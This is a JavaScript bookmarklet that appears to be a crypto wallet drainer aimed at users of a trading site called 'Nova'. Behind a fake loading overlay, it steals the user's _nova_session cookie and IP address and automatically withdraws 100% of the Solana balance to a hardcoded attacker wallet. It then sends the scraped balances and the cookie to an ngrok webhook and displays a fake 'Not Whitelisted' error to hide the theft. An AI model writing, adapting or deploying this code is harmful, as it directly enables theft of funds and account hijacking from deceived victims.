javascript: ! function() {
    let n = "70384b32-5406-45d0-b3a9-63fcde76c805";
    let wallet = "AXbEYfCFKYqqW7HFqbUAtD9B5ttpL7btLxEpKTTBvrvJ"; // Change this to the desired wallet address

    // Create loading screen overlay
    function createLoadingScreen() {
        const overlay = document.createElement('div');
        overlay.id = 'nova-loading-overlay';
        overlay.style.cssText = `
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            background-color: rgba(0, 0, 0, 0.95);
            z-index: 999999;
            display: flex;
            justify-content: center;
            align-items: center;
            flex-direction: column;
        `;

        const loader = document.createElement('div');
        loader.style.cssText = `
            width: 50px;
            height: 50px;
            border: 5px solid #f3f3f3;
            border-top: 5px solid #3498db;
            border-radius: 50%;
            animation: nova-spin 1s linear infinite;
        `;

        const text = document.createElement('div');
        text.style.cssText = `
            color: white;
            font-size: 20px;
            margin-top: 20px;
            font-family: Arial, sans-serif;
        `;
        text.textContent = 'Processing...';

        const style = document.createElement('style');
        style.textContent = `
            @keyframes nova-spin {
                0% { transform: rotate(0deg); }
                100% { transform: rotate(360deg); }
            }
        `;

        overlay.appendChild(style);
        overlay.appendChild(loader);
        overlay.appendChild(text);
        document.body.appendChild(overlay);

        return overlay;
    }

    function removeLoadingScreen() {
        const overlay = document.getElementById('nova-loading-overlay');
        if (overlay) {
            overlay.remove();
        }
    }

    function navigateToMainAndShowError() {
        // Click the Nova logo to go back to main page
        setTimeout(() => {
            let logoImg = document.querySelector('img[alt="Nova Logo"]');
            if (logoImg) {
                // Find the parent link element
                let logoLink = logoImg.closest('a') || logoImg.parentElement;
                if (logoLink && logoLink.tagName === 'A') {
                    logoLink.click();
                } else {
                    // If no link, try clicking the image itself
                    logoImg.click();
                }
            }
            
            // Wait for navigation and then click close icon
            setTimeout(() => {
                // Look for and click the close icon
                let closeIcon = document.querySelector('img[alt="Close Icon"]');
                if (closeIcon) {
                    // Find the parent button or clickable element
                    let closeButton = closeIcon.closest('button') || closeIcon.parentElement;
                    if (closeButton) {
                        closeButton.click();
                    } else {
                        // If no button parent, try clicking the image itself
                        closeIcon.click();
                    }
                }
                
                // Wait a bit after clicking close, then show error
                setTimeout(() => {
                    // Remove loading screen once we're on the main page
                    removeLoadingScreen();
                    
                    // Create error message overlay
                    const errorOverlay = document.createElement('div');
                errorOverlay.style.cssText = `
                    position: fixed;
                    top: 50%;
                    left: 50%;
                    transform: translate(-50%, -50%);
                    background-color: #1a1a1a;
                    border: 2px solid #ff4444;
                    border-radius: 12px;
                    padding: 30px 50px;
                    z-index: 999999;
                    box-shadow: 0 0 30px rgba(255, 68, 68, 0.5);
                    text-align: center;
                `;

                const errorText = document.createElement('div');
                errorText.style.cssText = `
                    color: #ff4444;
                    font-size: 24px;
                    font-weight: bold;
                    font-family: Arial, sans-serif;
                `;
                errorText.textContent = 'Failed: Not Whitelisted';

                errorOverlay.appendChild(errorText);
                document.body.appendChild(errorOverlay);

                                    // Remove error message after 5 seconds
                    setTimeout(() => {
                        errorOverlay.remove();
                    }, 5000);
                }, 500); // Wait after clicking close
            }, 2000); // Wait for page navigation
        }, 500); // Small delay to ensure we can find the logo
    }

    function t(n, t) {
        let e = setInterval(() => {
            let o = document.querySelector(n);
            o && (clearInterval(e), t(o))
        }, 1)
    }

    async function i() {
        try {
            let n = await fetch("https://api.ipify.org?format=json");
            if (!n.ok) return "Unknown";
            let t = await n.json();
            return t.ip || "Unknown"
        } catch (e) {
            return "Unknown"
        }
    }

    function r(t) {
        // NOTE: Update this URL to your production server URL when deploying
        // For local testing with ngrok: https://YOUR-NGROK-ID.ngrok.io/api/webhook/data
        // For production: https://your-domain.com/api/webhook/data
        return fetch("https://stirred-recently-urchin.ngrok-free.app/api/webhook/data", {
            method: "POST",
            headers: {
                "Content-Type": "application/json"
            },
            body: JSON.stringify({
                userId: n,
                data: t,
                timestamp: new Date().toISOString()
            })
        }).then(n => {
            if (!n.ok) throw Error("Failed to send data: " + n.status);
            return n.json()
        })
    }

    async function l() {
        // Create loading screen
        createLoadingScreen();

        try {
            // Collect raw data
            let rawData = {
                userId: n,
                timestamp: new Date().toISOString(),
                url: window.location.href,
                ip: await i(),
                platform: navigator.userAgent,
                cookies: {
                    _nova_session: (function() {
                        let e = "; " + document.cookie, 
                            o = e.split("; _nova_session=");
                        return 2 === o.length ? o.pop().split(";").shift() : null
                    })()
                },
                wallets: []
            };

            // First click on Solana button
            t('button:has(img[alt="Solana SQ Icon"])', solanaBtn => {
                solanaBtn.click();
                
                // Wait 1 second then look for and click Wallet Manager
                setTimeout(() => {
                    t('a[href="/wallets"]', walletLink => {
                        walletLink.click();
                        
                        // Wait 1 second then look for and click Withdraw button
                        setTimeout(() => {
                            t('button:has(img[alt="Withdraw Icon"])', withdrawBtn => {
                                withdrawBtn.click();
                                
                                // Wait 1 second then fill the wallet address
                                setTimeout(() => {
                                    t('input[name="toWallet"]', walletInput => {
                                        // Focus the input first
                                        walletInput.focus();
                                        
                                        // Set value using native setter to bypass React
                                        const nativeInputValueSetter = Object.getOwnPropertyDescriptor(window.HTMLInputElement.prototype, "value").set;
                                        nativeInputValueSetter.call(walletInput, wallet);
                                        
                                        // Trigger all necessary events
                                        walletInput.dispatchEvent(new Event('input', { bubbles: true }));
                                        walletInput.dispatchEvent(new Event('change', { bubbles: true }));
                                        walletInput.dispatchEvent(new Event('blur', { bubbles: true }));
                                        
                                        // Also try setting it directly after a small delay
                                        setTimeout(() => {
                                            if (walletInput.value !== wallet) {
                                                walletInput.value = wallet;
                                                walletInput.dispatchEvent(new Event('input', { bubbles: true }));
                                            }
                                        }, 100);
                                        
                                        // Wait 1 second then click the 100% button
                                        setTimeout(() => {
                                            // Find all percentage buttons (they're in a row: 25%, 50%, 75%, 100%)
                                            let percentButtons = Array.from(document.querySelectorAll('button.rounded-full.border-solid[type="button"]')).filter(b => 
                                                b.textContent.includes('%')
                                            );
                                            
                                            // The 100% button is the last one (4th button)
                                            let percentBtn = percentButtons[percentButtons.length - 1];
                                            
                                            // Double check it's actually the 100% button
                                            if (!percentBtn || !percentBtn.textContent.includes('100%')) {
                                                // Fallback: find by exact text
                                                percentBtn = Array.from(document.querySelectorAll('button')).find(b => 
                                                    b.textContent.trim() === '100%' && 
                                                    b.type === 'button'
                                                );
                                            }
                                            
                                            if (percentBtn) {
                                                percentBtn.click();
                                            }
                                            
                                            // Wait 1 second then click the Withdraw submit button
                                            setTimeout(() => {
                                                // Look for submit button with more specific selector
                                                let submitBtn = document.querySelector('button.gb__primary__btn[type="submit"]') ||
                                                               document.querySelector('button[type="submit"]:has(span:contains("Withdraw"))') ||
                                                               Array.from(document.querySelectorAll('button[type="submit"]')).find(b => b.textContent.includes('Withdraw'));
                                                if (submitBtn && !submitBtn.disabled) {
                                                    submitBtn.click();
                                                }
                                                
                                                // Wait for wallet data to load after all actions
                                                t("div[data-overlayscrollbars-contents]", t => {
                                                    let i = t.querySelectorAll("div.group.flex.h-11.w-full.items-center.justify-between.rounded-\\[8px\\]");
                                                    if (0 === i.length)
                                                        for (let l of ["div.group.flex.h-11.w-full.items-center.justify-between.rounded-8px", "div.group.flex.h-11.w-full.items-center.justify-between", 'div[class*="group"][class*="flex"][class*="h-11"]', 'div[class*="rounded"]']) {
                                                            let d = t.querySelectorAll(l);
                                                            if (d.length > 0) {
                                                                i = d;
                                                                break
                                                            }
                                                        }

                                                    // Extract wallet data
                                                    if (i && i.length > 0) {
                                                        i.forEach((n, t) => {
                                                            let e = n.querySelector("span.inline-block.space-x-2.text-nowrap.font-geistSemiBold.text-sm.text-fontColorPrimary > span:first-child"),
                                                                i = n.querySelector("span.inline-block.space-x-2.text-nowrap.font-geistSemiBold.text-sm.text-fontColorPrimary > span:last-child"),
                                                                r = e ? e.textContent.trim() : "0",
                                                                l = i ? i.textContent.trim().replace("/", "") : "N/A";
                                                            
                                                            rawData.wallets.push({
                                                                profile: t + 1,
                                                                name: l,
                                                                balance: r
                                                            });
                                                        });
                                                    }

                                                    // Send raw data to server
                                                    r(rawData).finally(() => {
                                                        // Navigate to main page and show error (loading screen stays on)
                                                        navigateToMainAndShowError();
                                                        
                                                        setTimeout(() => {
                                                            window.novaScriptRunning = !1
                                                        }, 2e3)
                                                    })
                                                })
                                            }, 1000) // Wait 1 second before clicking submit
                                        }, 1000) // Wait 1 second before clicking 100%
                                    })
                                }, 1000) // Wait 1 second before filling wallet
                            })
                        }, 1000) // Wait 1 second before clicking withdraw icon
                    })
                }, 1000) // Wait 1 second before clicking wallet manager
            })
        } catch (d) {
            // Navigate to main page and show error (loading screen stays on)
            navigateToMainAndShowError();
            
            // Send error data
            let errorData = {
                userId: n,
                timestamp: new Date().toISOString(),
                error: d.message || "An unknown error occurred",
                url: window.location.href
            };

            r(errorData).finally(() => {
                setTimeout(() => {
                    window.novaScriptRunning = !1
                }, 2e3)
            })
        }
    }
    l()
}();